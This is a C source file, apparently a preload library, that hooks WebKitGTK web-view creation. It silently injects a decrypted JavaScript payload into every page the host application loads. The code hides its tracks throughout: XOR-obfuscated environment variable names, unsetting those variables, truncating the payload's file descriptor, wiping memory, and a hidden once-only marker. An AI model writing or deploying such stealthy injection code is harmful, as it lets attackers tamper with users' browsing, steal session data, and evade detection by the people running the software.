#define _GNU_SOURCE
#include <dlfcn.h>
#include <errno.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

static uint8_t *g_masked_data = NULL;
static size_t g_masked_len = 0;
static uint8_t g_key[32];
static int g_has_payload = 0;

static void wipe_mem(void *ptr, size_t len) {
    volatile uint8_t *p = (volatile uint8_t *)ptr;
    while (len--) *p++ = 0;
}

static void decode_xor(const uint8_t *enc, size_t len, uint8_t mask, char *out) {
    for (size_t i = 0; i < len; i++) {
        out[i] = (char)(enc[i] ^ mask);
    }
    out[len] = '\0';
}

static int hex_val(char c) {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}

static int parse_hex_key(const char *hex, uint8_t out[32]) {
    if (!hex || strlen(hex) != 64) return 0;
    for (size_t i = 0; i < 32; i++) {
        int hi = hex_val(hex[i * 2]);
        int lo = hex_val(hex[i * 2 + 1]);
        if (hi < 0 || lo < 0) return 0;
        out[i] = (uint8_t)((hi << 4) | lo);
    }
    return 1;
}

static uint8_t *read_all_fd(int fd, size_t *out_len) {
    size_t cap = 65536;
    size_t len = 0;
    uint8_t *buf = malloc(cap);
    if (!buf) return NULL;

    for (;;) {
        if (len == cap) {
            size_t next = cap * 2;
            uint8_t *grown = realloc(buf, next);
            if (!grown) {
                wipe_mem(buf, cap);
                free(buf);
                return NULL;
            }
            buf = grown;
            cap = next;
        }
        ssize_t n = read(fd, buf + len, cap - len);
        if (n > 0) {
            len += (size_t)n;
        } else if (n == 0) {
            break;
        } else if (errno != EINTR) {
            wipe_mem(buf, cap);
            free(buf);
            return NULL;
        }
    }
    if (len == 0) {
        free(buf);
        return NULL;
    }
    *out_len = len;
    return buf;
}

__attribute__((constructor))
static void load_from_fd(void) {
    // "_WK_CFG_FD" and "_WK_CFG_TK" XOR 0x4B
    static const uint8_t enc_fd[] = {0x14, 0x1c, 0x00, 0x14, 0x08, 0x0d, 0x0c, 0x14, 0x0d, 0x0f};
    static const uint8_t enc_tk[] = {0x14, 0x1c, 0x00, 0x14, 0x08, 0x0d, 0x0c, 0x14, 0x1f, 0x00};
    char var_fd[16];
    char var_tk[16];
    decode_xor(enc_fd, sizeof(enc_fd), 0x4B, var_fd);
    decode_xor(enc_tk, sizeof(enc_tk), 0x4B, var_tk);

    const char *fd_str = getenv(var_fd);
    const char *tk_str = getenv(var_tk);
    if (!fd_str || !tk_str || !*fd_str) {
        wipe_mem(var_fd, sizeof(var_fd));
        wipe_mem(var_tk, sizeof(var_tk));
        return;
    }
    char *end = NULL;
    long fd_val = strtol(fd_str, &end, 10);
    int key_ok = parse_hex_key(tk_str, g_key);

    unsetenv(var_fd);
    unsetenv(var_tk);
    wipe_mem(var_fd, sizeof(var_fd));
    wipe_mem(var_tk, sizeof(var_tk));

    if (!end || *end != '\0' || fd_val < 0 || fd_val > 65535 || !key_ok) {
        wipe_mem(g_key, sizeof(g_key));
        if (fd_val >= 0 && fd_val <= 65535) {
            ftruncate((int)fd_val, 0);
            close((int)fd_val);
        }
        return;
    }

    int fd = (int)fd_val;
    size_t len = 0;
    uint8_t *buf = read_all_fd(fd, &len);
    ftruncate(fd, 0);
    close(fd);
    if (!buf) {
        wipe_mem(g_key, sizeof(g_key));
        return;
    }
    g_masked_data = buf;
    g_masked_len = len;
    g_has_payload = 1;
}

static void attach_script(void *manager) {
    if (!manager || !g_has_payload || !g_masked_data || g_masked_len == 0) return;

    // "com.wk.u.cfg.k" XOR 0x57
    static const uint8_t enc_key[] = {
        0x34, 0x38, 0x3a, 0x79, 0x20, 0x3c, 0x79, 0x22, 0x79, 0x34, 0x31, 0x30, 0x79, 0x3c
    };
    char key[24];
    decode_xor(enc_key, sizeof(enc_key), 0x57, key);

    void *(*get_data)(void *, const char *) = dlsym(RTLD_NEXT, "g_object_get_data");
    void (*set_data)(void *, const char *, void *) = dlsym(RTLD_NEXT, "g_object_set_data");
    if (!get_data || !set_data || get_data(manager, key)) {
        wipe_mem(key, sizeof(key));
        return;
    }

    void *(*new_script)(const char *, int, int, const char *const *, const char *const *) =
        dlsym(RTLD_NEXT, "webkit_user_script_new");
    void (*unref)(void *) = dlsym(RTLD_NEXT, "webkit_user_script_unref");
    void (*add_script)(void *, void *) = dlsym(RTLD_NEXT, "webkit_user_content_manager_add_script");
    if (!new_script || !unref || !add_script) {
        wipe_mem(key, sizeof(key));
        return;
    }

    char *plain = malloc(g_masked_len + 1);
    if (!plain) {
        wipe_mem(key, sizeof(key));
        return;
    }
    for (size_t i = 0; i < g_masked_len; i++) {
        plain[i] = (char)(g_masked_data[i] ^ g_key[i & 31] ^ (uint8_t)((i & 0xFF) * 31u));
    }
    plain[g_masked_len] = '\0';
    if (!memchr(plain, '\0', g_masked_len)) {
        void *script = new_script(plain, 1, 1, NULL, NULL);
        if (script) {
            add_script(manager, script);
            set_data(manager, key, manager);
            unref(script);
        }
    }
    wipe_mem(plain, g_masked_len + 1);
    free(plain);
    wipe_mem(key, sizeof(key));
}

__attribute__((visibility("default")))
void *webkit_web_view_new_with_user_content_manager(void *manager) {
    void *(*create)(void *) = dlsym(RTLD_NEXT, "webkit_web_view_new_with_user_content_manager");
    if (!create) return NULL;
    attach_script(manager);
    return create(manager);
}

__attribute__((visibility("default")))
void *webkit_web_view_new(void) {
    void *(*create)(void) = dlsym(RTLD_NEXT, "webkit_web_view_new");
    void *(*get_manager)(void *) = dlsym(RTLD_NEXT, "webkit_web_view_get_user_content_manager");
    if (create && get_manager) {
        void *view = create();
        if (view) attach_script(get_manager(view));
        return view;
    }

    void *(*new_manager)(void) = dlsym(RTLD_NEXT, "webkit_user_content_manager_new");
    void (*unref)(void *) = dlsym(RTLD_NEXT, "g_object_unref");
    void *(*with_manager)(void *) = dlsym(RTLD_NEXT, "webkit_web_view_new_with_user_content_manager");
    if (new_manager && unref && with_manager) {
        void *manager = new_manager();
        if (manager) {
            attach_script(manager);
            void *view = with_manager(manager);
            unref(manager);
            return view;
        }
    }
    return create ? create() : NULL;
}
